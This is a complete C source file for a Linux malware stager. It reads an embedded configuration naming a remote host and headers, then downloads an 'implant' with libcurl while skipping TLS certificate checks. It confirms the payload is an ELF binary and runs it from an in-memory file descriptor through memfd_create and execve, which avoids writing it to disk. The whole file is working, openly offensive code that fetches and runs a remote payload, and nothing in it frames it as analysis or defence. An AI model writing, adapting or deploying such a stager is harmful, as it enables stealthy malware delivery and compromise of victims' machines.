#define _GNU_SOURCE
#include <stdlib.h>
#include <string.h>
#include <stdio.h>
#include <unistd.h>
#include <stdint.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <fcntl.h>
#include <errno.h>
#include <curl/curl.h>

#ifndef CONFIG_BYTES
#define CONFIG_BYTES {0}
#endif

static const uint8_t s_cfg[] = CONFIG_BYTES;

typedef struct {
    char* host;
    int   port;
    int   secure;
    char* uri;
    char* user_agent;
    char** headers;
    int    header_count;
} StagerConfig;

static uint32_t read_le32(const uint8_t* b, size_t off)
{
    return (uint32_t)b[off]
         | ((uint32_t)b[off + 1] << 8)
         | ((uint32_t)b[off + 2] << 16)
         | ((uint32_t)b[off + 3] << 24);
}

static char* read_str(const uint8_t* buf, size_t len, size_t* off)
{
    if ( *off + 4 > len )
        return NULL;
    uint32_t slen = read_le32(buf, *off);
    *off += 4;
    if ( slen == 0 ) {
        char* e = strdup("");
        return e;
    }
    if ( *off + slen > len )
        return NULL;
    char* s = malloc(slen + 1);
    if ( !s )
        return NULL;
    memcpy(s, buf + *off, slen);
    s[slen] = '\0';
    *off += slen;
    return s;
}

static int parse_config(StagerConfig* c, const uint8_t* buf, size_t len)
{
    memset(c, 0, sizeof(*c));
    size_t off = 0;

    c->host = read_str(buf, len, &off);
    if ( off + 4 > len || !c->host )
        return -1;
    c->port = (int)read_le32(buf, off);
    off += 4;
    if ( off + 4 > len )
        return -1;
    c->secure = (int)read_le32(buf, off);
    off += 4;
    c->uri = read_str(buf, len, &off);
    if ( !c->uri )
        return -1;
    c->user_agent = read_str(buf, len, &off);
    if ( !c->user_agent )
        return -1;
    if ( off + 4 > len )
        return -1;
    c->header_count = (int)read_le32(buf, off);
    off += 4;
    if ( c->header_count < 0 || c->header_count > 32 )
        return -1;
    if ( c->header_count > 0 ) {
        c->headers = calloc((size_t)c->header_count, sizeof(char*));
        if ( !c->headers )
            return -1;
        for ( int i = 0; i < c->header_count; i++ ) {
            c->headers[i] = read_str(buf, len, &off);
            if ( !c->headers[i] )
                return -1;
        }
    }
    return 0;
}

static void free_config(StagerConfig* c)
{
    free(c->host);
    free(c->uri);
    free(c->user_agent);
    if ( c->headers ) {
        for ( int i = 0; i < c->header_count; i++ )
            free(c->headers[i]);
        free(c->headers);
    }
}

typedef struct {
    uint8_t* data;
    size_t   len;
    size_t   cap;
} Blob;

static size_t write_cb(void* ptr, size_t size, size_t nmemb, void* userdata)
{
    Blob* b = userdata;
    size_t n = size * nmemb;
    if ( b->len + n > b->cap ) {
        size_t nc = b->cap ? b->cap * 2 : 65536;
        while ( nc < b->len + n )
            nc *= 2;
        uint8_t* p = realloc(b->data, nc);
        if ( !p )
            return 0;
        b->data = p;
        b->cap = nc;
    }
    memcpy(b->data + b->len, ptr, n);
    b->len += n;
    return n;
}

static int download_implant(const StagerConfig* c, Blob* out)
{
    char url[512];
    snprintf(url, sizeof(url), "%s://%s:%d%s",
             c->secure ? "https" : "http", c->host, c->port, c->uri);

    CURL* curl = curl_easy_init();
    if ( !curl )
        return -1;

    struct curl_slist* hdrs = NULL;
    char ua[640];
    snprintf(ua, sizeof(ua), "User-Agent: %s", c->user_agent);
    hdrs = curl_slist_append(hdrs, ua);
    for ( int i = 0; i < c->header_count; i++ ) {
        if ( c->headers[i] && c->headers[i][0] )
            hdrs = curl_slist_append(hdrs, c->headers[i]);
    }

    curl_easy_setopt(curl, CURLOPT_URL, url);
    curl_easy_setopt(curl, CURLOPT_HTTPHEADER, hdrs);
    curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, write_cb);
    curl_easy_setopt(curl, CURLOPT_WRITEDATA, out);
    curl_easy_setopt(curl, CURLOPT_TIMEOUT, 120L);
    curl_easy_setopt(curl, CURLOPT_FOLLOWLOCATION, 1L);
    if ( c->secure )
        curl_easy_setopt(curl, CURLOPT_SSL_VERIFYPEER, 0L);

    CURLcode rc = curl_easy_perform(curl);
    long http_code = 0;
    curl_easy_getinfo(curl, CURLINFO_RESPONSE_CODE, &http_code);

    curl_slist_free_all(hdrs);
    curl_easy_cleanup(curl);

    if ( rc != CURLE_OK || http_code < 200 || http_code >= 300 )
        return -1;
    if ( out->len < 4 )
        return -1;
    if ( out->data[0] != 0x7f || out->data[1] != 'E'
         || out->data[2] != 'L' || out->data[3] != 'F' )
        return -1;
    return 0;
}

static int memfd_exec(const uint8_t* elf, size_t len)
{
    int fd = (int)syscall(SYS_memfd_create, "m", 0);
    if ( fd < 0 )
        return -1;

    size_t off = 0;
    while ( off < len ) {
        ssize_t n = write(fd, elf + off, len - off);
        if ( n <= 0 ) {
            close(fd);
            return -1;
        }
        off += (size_t)n;
    }

    char path[64];
    snprintf(path, sizeof(path), "/proc/self/fd/%d", fd);

    char* const argv[] = { path, NULL };
    execve(path, argv, environ);
    close(fd);
    return -1;
}

int main(void)
{
    StagerConfig cfg;
    if ( parse_config(&cfg, s_cfg, sizeof(s_cfg)) != 0 )
        return 1;

    Blob blob = {0};
    if ( download_implant(&cfg, &blob) != 0 ) {
        free_config(&cfg);
        free(blob.data);
        return 2;
    }

    int rc = memfd_exec(blob.data, blob.len);
    free_config(&cfg);
    free(blob.data);
    return rc == 0 ? 0 : 3;
}